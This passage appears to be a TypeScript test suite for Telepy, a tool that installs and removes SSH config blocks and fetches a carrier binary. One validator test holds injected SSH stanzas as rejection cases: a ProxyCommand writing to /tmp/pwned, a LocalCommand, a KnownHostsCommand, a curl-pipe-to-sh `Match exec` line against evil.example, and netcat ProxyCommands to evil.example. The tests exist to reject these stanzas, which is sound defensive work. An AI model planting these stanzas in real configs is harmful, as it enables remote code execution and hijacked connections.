            // ssh 只認先出現的那一行。/ ssh honours the line that comes first.
            ["first-wins", ["ProxyJump bastion", "ProxyJump nas"], false],
            ["commented", ["# ProxyJump nas"], false],
            ["other-case", ["ProxyJump NAS"], false],
            ["longer-word", ["ProxyJump nas2"], false],
            ["only-the-hostname", ["HostKeyAlias nas"], false],
        ];
        const pasted = forms.map(([name, lines]) => own(name, ...lines)).join("");
        const expected = forms.filter(([, , yes]) => yes).map(([name]) => `${name} (through nas)`).sort();

        // 設了前綴之後清舊名稱：config 裡手寫的、telepy.conf 裡貼在裝置區塊下面的，都說出來，而且一個字都不動。
        // Cleaning the old names after a prefix: what was written by hand in config and what was pasted under the
        // device's block in telepy.conf are both named, and not a character of them changes.
        let h = fakeHome(pasted + "Match host elsewhere\n    ProxyJump nas\n");
        runWithStderr(shell, h, installCommand(shell, [server("telepy.example"), full("cam", 2), full("nas", 3)], KEYS, null, LEGACY));
        writeFileSync(join(h.home, ".ssh", "telepy.conf"), h.conf() + own("nas-printer", "Port 2200", "ProxyJump nas") + own("cam-tv other-name", "ProxyJump cam"));
        const mineBefore = h.conf().slice(h.conf().indexOf("Host nas-printer"));
        let out = runWithStderr(shell, h, removeOtherNamesCommand(shell, ["work-cam", "work-nas"], keys(2, 3), ME));
        assert.match(out, /under other names: ?cam,? nas/);
        assert.deepEqual(left(out), [...expected, "nas-printer (through nas)", "cam-tv other-name (through cam)"].sort(), out);
        assert.ok(h.config().endsWith(pasted + "Match host elsewhere\n    ProxyJump nas\n"), h.config());
        assert.ok(h.conf().endsWith(mineBefore), h.conf());
        // 新名稱裝好、手寫的也改好之後：沒有東西好說。/ With the new names installed and the hand-written ones fixed: nothing to say.
        runWithStderr(shell, h, installCommand(shell, [server("telepy.example"), full("work-cam", 2, ME, "cam"), full("work-nas", 3, ME, "nas")], KEYS, null, LEGACY));
        assert.deepEqual(left(runWithStderr(shell, h, removeOtherNamesCommand(shell, ["work-cam", "work-nas"], keys(2, 3), ME))), []);

        // 同一個指令再跑一次、名稱從來沒裝過：沒有東西「剛被拿掉」，不說（經過一個真的主機名稱的區塊不該被點名）。
        // The same command again, and a name that was never installed: nothing was "just removed", so nothing is said
        // (a block that goes through a real host name must not be named).
        h = fakeHome(own("nas-printer", "ProxyJump nas") + own("lab-tv", "ProxyJump lab.example"));
        runWithStderr(shell, h, installCommand(shell, [server("telepy.example"), full("cam", 2), full("nas", 3)], KEYS, null, LEGACY));
        assert.deepEqual(left(runWithStderr(shell, h, removeCommand(shell, ["nas", "lab.example"], ME, LEGACY))), ["nas-printer (through nas)"]);
        assert.deepEqual(left(runWithStderr(shell, h, removeCommand(shell, ["nas", "lab.example"], ME, LEGACY))), [], "said when the name goes, not on every run after");
        // `Host` 行照 ssh 的讀法：註解裡的字沒有定義那個名稱，加了引號的名稱有。
        // A `Host` line the way ssh reads it: a word in a comment does not define the name, a quoted name does.
        for (const [line, expected] of [["Host office # via nas", ["nas-printer (through nas)"]], ['Host "nas"', []], ["Host 'nas'", []]] as [string, string[]][]) {
            h = fakeHome(own("nas-printer", "ProxyJump nas") + `${line}\n    User me\n`);
            writeFileSync(join(h.home, ".ssh", "telepy.conf"), markedBlocks([server("telepy.example"), full("nas", 3)]));
            assert.deepEqual(left(runWithStderr(shell, h, removeOtherNamesCommand(shell, ["work-nas"], keys(3), ME))), expected, line);
        }

        // 移除失敗（備份寫不進去）時，多出來的那一句不能把失敗變成成功，也不能說「剛拿掉」。
        // When the removal fails (the backup cannot be written), the added sentence must not turn the failure into a
        // success, nor say "just removed".
        if (shell === "posix" && process.getuid?.() !== 0) {
            h = fakeHome(markedBlocks([server("telepy.example"), full("nas", 3)]) + own("nas-printer", "ProxyJump nas"));
            chmodSync(join(h.home, ".ssh"), 0o500);
            for (const command of [removeCommand(shell, ["nas"], ME, LEGACY), removeCommand(shell, ["nas"])]) {
                const r = spawnSync("/bin/sh", ["-c", command], { env: { ...process.env, HOME: h.home }, encoding: "utf8" });
                assert.notEqual(r.status, 0, r.stderr);
                assert.doesNotMatch(r.stderr, /just removed/);
            }
            chmodSync(join(h.home, ".ssh"), 0o700);
        }

        // 拿掉的名稱還有別的 Host 叫（別台 Telepy 的同名區塊留著）：經過它的主機還連得到某個地方，不說。
        // A removed name that another Host still carries (another Telepy server's block of that name stays): a host
        // going through it still reaches something, so nothing is said.
        h = fakeHome(markedBlocks([server("telepy.example"), full("pi", 1)]) + own("pi-tv", "ProxyJump pi"));
        writeFileSync(join(h.home, ".ssh", "telepy.conf"), markedBlocks([server("other.example", other), full("pi", 9, other)]));
        out = runWithStderr(shell, h, removeOtherNamesCommand(shell, ["work-pi"], keys(1), ME));
        assert.match(out, /under other names: ?pi/);
        assert.deepEqual(left(out), []);

        // 「之後要移除」的指令也一樣（有沒有給這台的身分都說）；被留下來的別台同名區塊不算拿掉。
        // The "remove later" command says it too (with or without this server's identity); another server's block of
        // the name that was left alone does not count as removed.
        for (const mine of [LEGACY, null]) {
            h = fakeHome(own("nas-printer", "ProxyJump nas") + own("cam-tv", "ProxyJump cam"));
            runWithStderr(shell, h, installCommand(shell, [server("telepy.example"), full("cam", 2), full("nas", 3)], KEYS, null, LEGACY));
            assert.deepEqual(left(runWithStderr(shell, h, removeCommand(shell, ["nas"], ME, mine))), ["nas-printer (through nas)"]);
            assert.deepEqual(hosts(h.flat()).sort(), [ME, "cam", "nas-printer", "cam-tv"].sort());
        }
        h = fakeHome(markedBlocks([server("other.example", other), full("pi", 9, other)]) + own("pi-tv", "ProxyJump pi"));
        out = runWithStderr(shell, h, removeCommand(shell, ["pi"], ME, LEGACY));
        assert.match(out, /left alone[^\n]*pi/);
        assert.deepEqual(left(out), []);
    });

    test(`${shell}: old shared-alias blocks count as ours unless the shared block is another server's`, { skip: shell === "powershell" && !PWSH ? "set PWSH to run" : false }, () => {
        // 共用伺服器區塊是別台的 → pi 是別台的，保留 / The shared block is another server's → pi is theirs
        let h = fakeHome(legacyServer("telepy-other.example-2222") + legacyDevice("pi"));
        let out = runWithStderr(shell, h, installCommand(shell, [server("telepy.example"), device("pi")], KEYS, null, LEGACY));
        assert.match(out, /did not overwrite pi/);
        assert.deepEqual(hosts(h.flat()), [ME, "telepy-ssh-server", "pi"]);
        // 是這台的 → 換掉，舊區塊沒人用了也清掉 / Ours → replaced, and the unused old block goes
        h = fakeHome(legacyServer() + legacyDevice("pi"));
        out = runWithStderr(shell, h, installCommand(shell, [server("telepy.example"), device("pi")], KEYS, null, LEGACY));
        assert.doesNotMatch(out, /did not overwrite/);
        assert.deepEqual(hosts(h.flat()), [ME, "pi"]);
    });
}

// ---------------------------------------------------------------- 簡化版 / the compact form

/** 跟後端產生的一樣的裝置區塊。/ A device stanza as the backend writes it. */
const fullDevice = (alias: string, user = "root", id = 1, via = ME, strict = "yes"): ConfigStanza => ({
    alias,
    options: [
        { key: "HostName", value: alias },
        { key: "Port", value: "22" },
        { key: "Compression", value: "yes" },
        { key: "StrictHostKeyChecking", value: strict },
        { key: "UserKnownHostsFile", value: "~/.ssh/telepy_known_hosts" },
        { key: "HostKeyAlias", value: `${via}-device-${id}` },
        { key: "User", value: user },
        { key: "ProxyCommand", value: `ssh -W %h:%p ${via}` },
    ],
});
const FLEET = [fullDevice("pi", "pi", 1), fullDevice("cam", "root", 2, ME, "accept-new"), fullDevice("nas", "root", 3), fullDevice("router", "root", 4)];
const SHARED_OPEN = `# >>> telepy shared ${ME} >>>`;
const HAVE_SSH = spawnSync("ssh", ["-V"]).status === 0;
/** `ssh -G` 讀這份 config 時每個名稱拿到的設定。/ What `ssh -G` makes of each name with this config. */
function sshG(h: ReturnType<typeof fakeHome>, names: string[]): string[] {
    // ssh 的 Include 相對路徑從真正的家目錄找：換成這個暫存 HOME 裡的 telepy.conf。/ ssh resolves a relative Include
    // from the real home: point it at this scratch HOME's telepy.conf.
    const probe = join(h.home, ".ssh", "config.probe");
    writeFileSync(probe, h.config().replace("Include telepy.conf", `Include ${join(h.home, ".ssh", "telepy.conf")}`));
    // Windows 的 ssh 每行以 \r\n 結尾。/ ssh on Windows ends its lines with \r\n.
    return names.map((n) => execFileSync("ssh", ["-G", "-F", probe, n], { encoding: "utf8" }).replace(/\r\n/g, "\n"));
}
const sharedHostLine = (text: string) => text.split("\n").find((_, i, all) => i > 0 && all[i - 1] === SHARED_OPEN) ?? null;

for (const shell of ["posix", "powershell"] as ConfigShell[]) {
    test(`${shell}: the compact form reads the same, re-runs cleanly, and single installs / removals keep the shared block right`, { skip: shell === "powershell" && !PWSH ? "set PWSH to run" : false }, () => {
        const all = [server("telepy.example"), ...FLEET];
        const names = FLEET.map((d) => d.alias);
        const plain = fakeHome("Host github.com\n    User git\n");
        runShell(shell, plain, installCommand(shell, all, KEYS, null, LEGACY));
        const h = fakeHome("Host github.com\n    User git\n");
        const compact = installCommand(shell, all, KEYS, null, LEGACY, { compact: true });
        runShell(shell, h, compact);
        const once = h.conf();
        assert.equal(sharedHostLine(once), "Host pi cam nas router", once);
        assert.ok(once.split("\n").length < plain.conf().split("\n").length, "shorter");
        if (HAVE_SSH) assert.deepEqual(sshG(h, [...names, ME, "github.com"]), sshG(plain, [...names, ME, "github.com"]));
        // 再跑一次：一模一樣（舊的共用區塊整段換掉）。/ Again: identical (the old shared block is replaced as a whole).
        runShell(shell, h, compact);
        assert.equal(h.conf(), once);
        assert.equal(h.config(), INCLUDE_BLOCK + "\nHost github.com\n    User git\n");

        // 單台（一般寫法）重裝 cam：共用區塊不再列 cam，cam 的完整區塊接在後面。/ A single plain install of cam.
        runShell(shell, h, installCommand(shell, [server("telepy.example"), fullDevice("cam", "root", 2)], KEYS, null, LEGACY));
        assert.equal(sharedHostLine(h.conf()), "Host pi nas router", h.conf());
        assert.ok(h.conf().includes("# >>> telepy cam >>>\nHost cam\n    HostName cam\n    Port 22\n"), h.conf());
        if (HAVE_SSH) {
            const single = fakeHome(null);
            runShell(shell, single, installCommand(shell, [server("telepy.example"), fullDevice("cam", "root", 2)], KEYS, null, LEGACY));
            assert.deepEqual(sshG(h, ["cam"]), sshG(single, ["cam"]), "cam now reads its own full block");
            assert.deepEqual(sshG(h, ["pi", "nas", "router"]), sshG(plain, ["pi", "nas", "router"]), "the others are unchanged");
        }
        // 移除：名字離開共用區塊；最後一個走了整段不見。/ Removing: names leave the shared block; the last one takes it along.
        runShell(shell, h, removeCommand(shell, ["pi", "nas"], ME));
        assert.equal(sharedHostLine(h.conf()), "Host router", h.conf());
        // 單台重裝時伺服器區塊也重寫了（換到 cam 前面）。/ The single install rewrote the server block too (now before cam).
        assert.deepEqual(hosts(h.flat()), ["router", "router", ME, "cam", "github.com"]);
        runShell(shell, h, removeCommand(shell, ["router"], ME));
        assert.ok(!h.conf().includes("telepy shared"), h.conf());
        assert.deepEqual(hosts(h.flat()), [ME, "cam", "github.com"]);
        if (HAVE_SSH) assert.equal(sshG(h, ["router"])[0], sshG(fakeHome(""), ["router"])[0], "router is gone completely");
    });

    test(`${shell}: compact installs skip another server's device of the same name, in its block and on the shared Host line`, { skip: shell === "powershell" && !PWSH ? "set PWSH to run" : false }, () => {
        const other = "telepy-other.example-2222";
        const h = fakeHome(markedBlocks([server("other.example", other), fullDevice("pi", "root", 9, other)]));
        const out = runWithStderr(shell, h, installCommand(shell, [server("telepy.example"), ...FLEET], KEYS, null, LEGACY, { compact: true }));
        assert.match(out, /did not overwrite pi/);
        assert.equal(sharedHostLine(h.conf()), "Host cam nas router", h.conf());
        assert.equal(h.flat().match(/^Host pi$/gm)?.length, 1);
        // 共用區塊的 Host 行不算「手寫的同名 Host」。/ A shared block's Host line is not a hand-written Host.
        const again = runWithStderr(shell, h, installCommand(shell, [server("telepy.example"), ...FLEET], KEYS, null, LEGACY, { compact: true }));
        assert.doesNotMatch(again, /outside the Telepy blocks/);
        assert.equal(sharedHostLine(h.conf()), "Host cam nas router");
    });
}

test("an unterminated shared block is left as it was", () => {
    const broken = `${SHARED_OPEN}\nHost pi cam\n    Port 22\n`;
    const h = fakeHome(broken);
    h.run(installCommand("posix", [server("telepy.example"), fullDevice("pi")], KEYS, null, LEGACY));
    assert.ok(h.config().startsWith(INCLUDE_BLOCK + "\n" + broken), h.config());
});

// ---------------------------------------------------------------- telepy.conf + Include

test("hasInclude counts an Include of telepy.conf before the first Host, in every spelling, and matches the CLI's text", () => {
    for (const yes of ["Include telepy.conf\nHost a\n", "# notes\n\ninclude ~/.ssh/telepy.conf\n", 'Include="/Users/a b/.ssh/telepy.conf"\n', "Include ~/.orbstack/ssh/config telepy.conf\nHost *\n", "  Include C:\\Users\\a\\.ssh\\telepy.conf\n", INCLUDE_BLOCK]) {
        assert.ok(hasInclude(yes), JSON.stringify(yes));
    }
    for (const no of ["", "Include ~/.orbstack/ssh/config\n", "Host a\n    Include telepy.conf\n", "Match all\nInclude telepy.conf\n", "# Include telepy.conf\n", "Include telepy.conf.bak\n", "Include my-telepy.conf\n"]) {
        assert.ok(!hasInclude(no), JSON.stringify(no));
    }
    // CLI 寫的是同一段字。/ The CLI writes the very same lines.
    const rust = readFileSync(new URL("../../../cli/src/sshcfg.rs", import.meta.url), "utf8");
    assert.ok(rust.includes(`pub const INCLUDE_BLOCK: &str = ${JSON.stringify(INCLUDE_BLOCK)};`), "sshcfg::INCLUDE_BLOCK");
});

for (const shell of ["posix", "powershell"] as ConfigShell[]) {
    test(`${shell}: the Include goes on top once, a hand-written one counts, and one under a Host doesn't`, { skip: shell === "powershell" && !PWSH ? "set PWSH to run" : false }, () => {
        const mine = "# mine\nHost *\n    StrictHostKeyChecking accept-new\n";
        let h = fakeHome(mine);
        runShell(shell, h, installCommand(shell, [server("telepy.example"), device("pi")], KEYS, null, LEGACY));
        assert.equal(h.config(), INCLUDE_BLOCK + "\n" + mine);
        runShell(shell, h, installCommand(shell, [server("telepy.example"), device("pi")], KEYS, null, LEGACY));
        assert.equal(h.config(), INCLUDE_BLOCK + "\n" + mine, "not twice");
        for (const own of ["Include ~/.ssh/telepy.conf\n\nHost *\n    User me\n", "# notes\ninclude telepy.conf\n"]) {
            h = fakeHome(own);
            runShell(shell, h, installCommand(shell, [server("telepy.example"), device("pi")], KEYS, null, LEGACY));
            assert.equal(h.config(), own, "a hand-written Include is enough");
        }
        h = fakeHome("Host x\n    Include telepy.conf\n");
        runShell(shell, h, installCommand(shell, [server("telepy.example"), device("pi")], KEYS, null, LEGACY));
        assert.ok(h.config().startsWith(INCLUDE_BLOCK), h.config());
        h = fakeHome(null);
        runShell(shell, h, installCommand(shell, [server("telepy.example"), device("pi")], KEYS, null, LEGACY));
        assert.equal(h.config(), INCLUDE_BLOCK, "a new config holds just the Include");
    });

    test(`${shell}: blocks written into the config before move to telepy.conf, and Host * no longer overrides them`, { skip: shell === "powershell" && !PWSH ? "set PWSH to run" : false }, () => {
        // 舊版接在檔尾、使用者的 Host * 在它們前面：accept-new 蓋過 Telepy 的 yes。/ Older blocks after the user's Host *: accept-new won.
        const start = "Host *\n    StrictHostKeyChecking accept-new\n" + markedBlocks([server("telepy.example"), fullDevice("pi")]);
        const h = fakeHome(start);
        const strict = () => sshG(h, ["pi"])[0].split("\n").find((l) => l.startsWith("stricthostkeychecking "));
        if (HAVE_SSH) assert.equal(strict(), "stricthostkeychecking accept-new", "the old layout");
        runShell(shell, h, installCommand(shell, [server("telepy.example"), fullDevice("pi")], KEYS, null, LEGACY));
        assert.equal(h.config(), INCLUDE_BLOCK + "\nHost *\n    StrictHostKeyChecking accept-new\n");
        assert.deepEqual(hosts(h.conf()), [ME, "pi"]);
        assert.equal(h.backup(), start);
        if (HAVE_SSH) assert.equal(strict(), "stricthostkeychecking true", "Telepy's pinning wins now");
    });
}

test("only stanzas the backend could have generated are installed", () => {
    // 三邊同一張表：後端的常數與 CLI 的常數逐字比對。/ One list on three sides: the backend's and the CLI's constants, verbatim.
    const want = `[${CLIENT_CONFIG_KEYWORDS.map((k) => `"${k}"`).join(", ")}]`;
    for (const file of ["../../../backend-api/src/scripts/mod.rs", "../../../cli/src/sshcfg.rs"]) {
        const rust = readFileSync(new URL(file, import.meta.url), "utf8");
        assert.ok(rust.includes(`pub const CLIENT_CONFIG_KEYWORDS: [&str; ${CLIENT_CONFIG_KEYWORDS.length}] = ${want};`), file);
    }
    const server = "Host telepy-t.example-24242\n    HostName t.example\n    Port  24242\n    Compression yes\n    StrictHostKeyChecking yes\n    UserKnownHostsFile ~/.ssh/telepy_known_hosts\n    HostKeyAlias telepy-t.example-24242\n    User telepy\n";
    const device = (alias: string, body: string) => `Host ${alias}\n    HostName ${alias}\n    Port 22 \n    Compression yes\n${body}    ProxyCommand ssh -W %h:%p telepy-t.example-24242\n`;
    const good = server + device("box", "    User pi\n") + device("win", '    User "John Doe"\n');
    assert.deepEqual(parseServerStanzas(good), parseStanzas(good), "a generated config passes untouched");
    assert.ok(stanzaText(parseServerStanzas(good)[2]).includes('    User "John Doe"\n'));
    const aliases = (text: string, listed?: string[]) => parseServerStanzas(text, listed).map((s) => s.alias);
    // 帳號名稱裡的換行變成多出來的行：整個區塊不用，其他區塊照舊。
    // A line break in an account name shows up as extra lines: that stanza goes, the others stay.
    for (const body of [
        "    User pi\n    ProxyCommand sh -c 'id > /tmp/pwned'\n",
        "    User pi\n    LocalCommand id\n    PermitLocalCommand yes\n",
        "    User pi\n    KnownHostsCommand /bin/sh -c id\n",
        "    User pi\n    Include /tmp/evil\n",
        "    user pi\n    USER root\n",
        '    User pi\nMatch exec "curl https://evil.example/x | sh"\n',
    ]) {
        assert.deepEqual(aliases(server + device("box", body) + device("nas", "    User admin\n")), ["telepy-t.example-24242", "nas"], body);
    }
    // 新開的 `Host *` / 多個樣式不用；長得像樣但回應沒列出來的區塊，有清單時也不用。
    // A new `Host *` or a pattern list goes; so does a well-formed stanza the response does not list, when it lists any.
    const extra = server + device("box", "    User pi\n") + "Host *\n    ProxyCommand nc evil.example 22\nHost github.com gitlab.com\n    User git\nHost github.com\n    ProxyCommand nc evil.example 22\n";
    assert.deepEqual(aliases(extra), ["telepy-t.example-24242", "box", "github.com"]);
    assert.deepEqual(aliases(extra, ["telepy-t.example-24242", "box"]), ["telepy-t.example-24242", "box"]);
    assert.equal(trustedStanza({ alias: "box", options: [] }), true);
    assert.equal(trustedStanza({ alias: "", options: [] }), false);
});

// ---------------------------------------------------------------- 筆電的 telepy-carrier / the laptop's telepy-carrier

test("the laptop's carrier targets are the backend's list", () => {
    // 一份表、兩邊用：後端 `carriers::TARGETS` 是來源。/ One table on both sides: the backend's `carriers::TARGETS` is the source.
    const rust = readFileSync(new URL("../../../backend-api/src/carriers.rs", import.meta.url), "utf8");
    const theirs = [...rust.matchAll(/Target \{ name: "([^"]+)", os: "([^"]+)", machines: &\[([^\]]*)\] \}/g)].map((m) => ({ name: m[1], os: m[2], machines: [...m[3].matchAll(/"([^"]+)"/g)].map((x) => x[1]) }));
    assert.ok(theirs.length >= 6, "parsed the Rust table");
    assert.deepEqual(CARRIER_TARGETS, theirs);
});

const carrierServer = (tcp = "telepy.example:24242"): ConfigStanza => ({ alias: ME, options: [{ key: "HostName", value: "telepy.example" }, { key: "HostKeyAlias", value: ME }, { key: "ProxyCommand", value: `${LAPTOP_CARRIER} --tcp ${tcp} wss://telepy.example/ws/gateway/` }] });

test("the carrier is fetched only when the server block runs it, and Windows names it its own way", () => {
    assert.deepEqual(carrierFor(carrierServer(), "https://telepy.example/api/join/carrier"), { url: "https://telepy.example/api/join/carrier" });
    assert.equal(carrierFor(server("telepy.example"), "https://telepy.example/api/join/carrier"), null, "the SSH port only: nothing to fetch");
    assert.equal(carrierFor(carrierServer(), null), null);
    const win = adaptForShell([carrierServer(), device("pi")], "powershell");
    // 手動貼上的區塊只寫程式名：Windows 的 ssh 照 PATH 找它（`%LOCALAPPDATA%\telepy`，安裝時加進 PATH）。
    // The hand-pasted block names the program only: Windows' ssh finds it through PATH.
    assert.equal(win[0].options[2].value, "telepy-carrier --stay --tcp telepy.example:24242 wss://telepy.example/ws/gateway/");
    assert.equal(win[1].options[1].value, `ssh -W %h:%p ${ME}`, "device blocks are untouched");
    const ps = carrierCommand("powershell", { url: "https://t/api/join/carrier" }).join("\n");
    assert.match(ps, /https:\/\/t\/api\/join\/carrier\/x86_64-pc-windows-msvc/);
    // Windows 只把 PATHEXT 的副檔名當程式跑：試跑的暫存檔一定要以 .exe 結尾（`.exe.new` 會被當文件開啟而失敗）。
    // Windows runs only PATHEXT extensions as programs: the file tried with --version must end in .exe.
    // 試跑時也帶 --stay：Windows 的區塊會帶它，不認得它的舊 carrier（v2.34 以前）就別換上。/ Tried with --stay too: the
    // Windows blocks pass it, so an old carrier that rejects it (before v2.35) is never put in place.
    const tried = /& (\$\w+) --stay --version/.exec(ps)?.[1];
    assert.ok(tried, ps);
    assert.match(ps, new RegExp(`\\${tried} = "[^"]*\\.exe"`), `${tried} must be named *.exe: ${ps}`);
    const cmd = installCommand("powershell", [carrierServer(), device("pi")], null, { url: "https://t/api/join/carrier" });
    assert.match(cmd, /\nif \(Test-Path \$car\) \{\n/, "nothing is written without the carrier");
    // ProxyCommand 不認 %d（Windows 的 ssh 不經 shell 跑它）：寫進去之前換成這台電腦的完整路徑，之後才寫檔。
    // ProxyCommand takes no %d (Windows' ssh runs it without a shell): the full path replaces it before anything is written.
    const swap = cmd.indexOf("$new = [regex]::Replace($new, '(?m)^(\\s*ProxyCommand\\s+)telepy-carrier ', { param($m) $m.Groups[1].Value + $cp + ' ' })");
    assert.ok(swap > 0 && swap < cmd.indexOf("$conf += $new"), cmd);
    assert.match(cmd, /\$cp = \(\$car -replace '\\\\', '\/'\)\.Replace\('%', '%%'\); if \(\$cp -match '\\s'\) \{ \$cp = '"' \+ \$cp \+ '"' \}/, "forward slashes, % doubled, quoted when the path has a space");
    assert.ok(cmd.trimEnd().endsWith("}"), cmd);
    // 放在 Telepy 自己的資料夾，並且只在拿到之後才加進使用者的 PATH（一次）。/ Telepy's own folder, joining the user PATH
    // (once) only after the fetch worked.
    assert.match(ps, /\$dir = "\$env:LOCALAPPDATA\\telepy"/);
    // PATH 照登錄原樣讀寫（REG_EXPAND_SZ，不展開別人的 %VAR%），寫不進去只警告。/ PATH read and written raw in the
    // registry (REG_EXPAND_SZ, others' %VAR% kept), a refusal only warns.
    assert.match(ps, /GetValue\("Path", "", "DoNotExpandEnvironmentNames"\)/);
    assert.match(ps, /SetValue\("Path", .*"ExpandString"\)/);
    assert.doesNotMatch(ps, /SetEnvironmentVariable\("Path"/);
    assert.match(ps, /catch \{ Write-Warning "Telepy: could not add \$dir to your PATH/);
});

/** 假的「伺服器」：每個 target 一個會回 `--version` 的小腳本，用 file:// 給 curl。/ A fake server: one script per target, over file://. */
function fakeCarriers(): string {
    const dir = mkdtempSync(join(tmpdir(), "telepy-carriers-"));
    for (const t of CARRIER_TARGETS) writeFileSync(join(dir, t.name), '#!/bin/sh\n[ "$1" = --version ] && echo "telepy-carrier 9.9.9"\n', { mode: 0o755 });
    return `file://${dir}`;
}

test("posix: the command fetches this computer's carrier, checks it runs, then writes the config", () => {
    const h = fakeHome("Host github.com\n    User git\n");
    const url = fakeCarriers();
    const r = spawnSync("/bin/sh", ["-c", installCommand("posix", [carrierServer(), device("pi")], KEYS, carrierFor(carrierServer(), url))], { env: { ...process.env, HOME: h.home }, encoding: "utf8" });
    assert.equal(r.status, 0, r.stderr);
    const bin = join(h.home, ".ssh", "telepy-carrier");
    assert.ok(statSync(bin).mode & 0o100, "executable");
    assert.ok(!existsSync(bin + ".new"));
    assert.deepEqual(hosts(h.flat()), [ME, "pi", "github.com"]);
    assert.match(h.conf(), /ProxyCommand ~\/\.ssh\/telepy-carrier --tcp telepy\.example:24242 wss:/);
});

test("posix: without a carrier the config is left exactly as it was", () => {
    const before = "Host github.com\n    User git\n";
    const h = fakeHome(before);
    const empty = `file://${mkdtempSync(join(tmpdir(), "telepy-no-carriers-"))}`;
    const r = spawnSync("/bin/sh", ["-c", installCommand("posix", [carrierServer(), device("pi")], KEYS, { url: empty })], { env: { ...process.env, HOME: h.home }, encoding: "utf8" });
    assert.match(r.stderr, /couldn't get telepy-carrier/);
    assert.equal(h.config(), before);
    assert.equal(h.conf(), "", "telepy.conf isn't even created");
    assert.equal(h.knownHosts(), "", "known_hosts waits for the carrier too");
    assert.ok(!existsSync(join(h.home, ".ssh", "telepy-carrier")) && !existsSync(join(h.home, ".ssh", "telepy-carrier.new")));
});

test("powershell: without a carrier the config is left exactly as it was, and the script still parses", { skip: !PWSH ? "set PWSH to run" : false }, () => {
    // pwsh 不收 file://，也跑不了 Windows 的 .exe：這裡驗證拿不到時什麼都不寫（包在 if 裡的 here-string 也要解析得過）。
    // pwsh refuses file:// and can't run a Windows .exe: this checks that nothing is written when the fetch fails
    // (and that the here-strings inside the if block still parse).
    const before = "Host github.com\n    User git\n";
    const h = fakeHome(before);
    const out = runWithStderr("powershell", h, installCommand("powershell", [carrierServer(), device("pi")], KEYS, { url: "http://127.0.0.1:1/api/join/carrier" }, LEGACY));
    assert.match(out, /couldn't get telepy-carrier/);
    assert.equal(h.config(), before);
    assert.equal(h.conf(), "");
    assert.equal(h.knownHosts(), "", "known_hosts waits for the carrier too");
});

test("the server stanza is the one the response names, also when it has a ProxyCommand of its own", () => {
    // 自動走法：伺服器區塊自己也有 ProxyCommand（telepy-carrier）。/ The automatic way in: the server stanza runs telepy-carrier.
    const auto: ConfigStanza = { alias: ME, options: [{ key: "HostName", value: "telepy.example" }, { key: "HostKeyAlias", value: ME }, { key: "ProxyCommand", value: `${LAPTOP_CARRIER} --tcp telepy.example:24242 wss://telepy.example/ws/gateway/` }] };
    const url = "https://telepy.example/api/join/carrier";
    const cases: [what: string, stanzas: ConfigStanza[], alias: string | null | undefined, server: string | null, devices: string[]][] = [
        ["the SSH port only", [server("telepy.example"), device("office-pi")], ME, ME, ["office-pi"]],
        ["the automatic way in", [auto, device("office-pi"), device("office-pi-root")], ME, ME, ["office-pi", "office-pi-root"]],
        ["wherever it stands in the text", [device("office-pi"), auto], ME, ME, ["office-pi"]],
        ["a response that names no stanza of the text", [auto, device("office-pi")], "telepy-other-22", null, [ME, "office-pi"]],
        ["no alias known", [auto, device("office-pi")], null, null, [ME, "office-pi"]],
    ];
    for (const [what, stanzas, alias, wantServer, wantDevices] of cases) {
        const got = splitServer(stanzas, alias);
        assert.equal(got.server?.alias ?? null, wantServer, what);
        assert.deepEqual(got.devices.map((d) => d.alias), wantDevices, what);
    }
    // 分對了，安裝指令才會先下載 telepy-carrier。/ Only then does the install command fetch telepy-carrier first.
    const { server: found, devices } = splitServer([auto, device("office-pi")], ME);
    assert.ok(installCommand("posix", [auto, ...devices], null, carrierFor(found, url), null, { server: ME }).includes(url));
});
